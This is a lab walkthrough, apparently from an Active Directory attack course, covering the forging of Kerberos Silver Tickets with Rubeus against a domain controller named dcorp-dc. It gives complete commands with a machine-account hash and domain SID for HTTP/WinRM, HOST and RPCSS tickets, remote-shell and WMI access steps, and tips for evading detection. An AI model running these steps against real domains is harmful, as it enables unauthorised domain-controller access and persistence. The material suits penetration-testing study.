# LO9 — Silver Ticket Attack (HTTP & WMI)

**Category:** Kerberos Attacks
**Tools:** Rubeus, Loader.exe
**Target:** `dcorp-dc` (Domain Controller)

---

## 🎯 Objective

Forge Silver Tickets for the following services on `dcorp-dc` to achieve command execution **without using `krbtgt` hash**:
- `HTTP` (WinRM / WinRS access)
- `WMI` (Windows Management Instrumentation)

---

## 💡 Concept

A **Silver Ticket** is a forged TGS (service ticket) signed with the **target machine's account hash** (not krbtgt). It grants access only to a specific service on a specific machine but is:
- More covert (no DC communication required)
- Useful for persistence once a machine account hash is obtained

**Required:** `dcorp-dc$` machine account hash + Domain SID

---

## 📋 Required Hashes

First, extract `dcorp-dc$` machine account hash (via LO8 DCSync or LO13 backdoor):

```
dcorp-dc$  →  RC4: a11561fff30217b2a30931b21b7b4da0
              AES256: 90847a186c2341d376c57a589dbcd0d4c22a65b3b306555275184fe269bb581d
```

> Use the `UndefinedLogonType` session entry (rc4_hmac_nt) from the dump — this ensures the ticket won't trigger anomaly detection based on logon type mismatches.

---

## 📋 Part 1 — Silver Ticket for HTTP (WinRM)

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver `
  /service:http/dcorp-dc.dollarcorp.moneycorp.local `
  /rc4:a11561fff30217b2a30931b21b7b4da0 `
  /sid:S-1-5-21-719815819-3726368948-3917688648 `
  /ldap `
  /user:Administrator `
  /domain:dollarcorp.moneycorp.local `
  /ptt
```

**Verify the ticket:**
```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args klist | Select-String "http/dcorp-dc" -Context 12,3
```

**Test access via WinRS:**
```powershell
winrs -r:dcorp-dc.dollarcorp.moneycorp.local cmd
```

---

## 📋 Part 2 — Silver Tickets for WMI

WMI access requires **2 tickets** — one for `host` service and one for `rpcss`:

**Ticket 1 — HOST:**
```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver `
  /service:host/dcorp-dc.dollarcorp.moneycorp.local `
  /rc4:a11561fff30217b2a30931b21b7b4da0 `
  /sid:S-1-5-21-719815819-3726368948-3917688648 `
  /ldap /user:Administrator /domain:dollarcorp.moneycorp.local /ptt
```

**Ticket 2 — RPCSS:**
```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args evasive-silver `
  /service:rpcss/dcorp-dc.dollarcorp.moneycorp.local `
  /rc4:a11561fff30217b2a30931b21b7b4da0 `
  /sid:S-1-5-21-719815819-3726368948-3917688648 `
  /ldap /user:Administrator /domain:dollarcorp.moneycorp.local /ptt
```

**Test WMI access:**
```powershell
C:\AD\Tools\InviShell\RunWithRegistryNonAdmin.bat
Get-WmiObject -Class win32_operatingsystem -ComputerName dcorp-dc
```

**Expected output:**
```
SystemDirectory : C:\Windows\system32
BuildNumber     : 20348
Version         : 10.0.20348
```

---

## 📌 Summary — Silver Ticket Service Mapping

| Service | Ticket Type | Access Method |
|---------|-------------|---------------|
| `http` | 1 ticket | WinRM / WinRS / PS Remoting |
| `host` + `rpcss` | 2 tickets | WMI (`Get-WmiObject`) |
| `cifs` | 1 ticket | File shares (`\\dcorp-dc\C$`) |
| `ldap` | 1 ticket | LDAP queries |

> **Answer:** Service for WinRS / PowerShell Remoting Silver Ticket = **`http`**
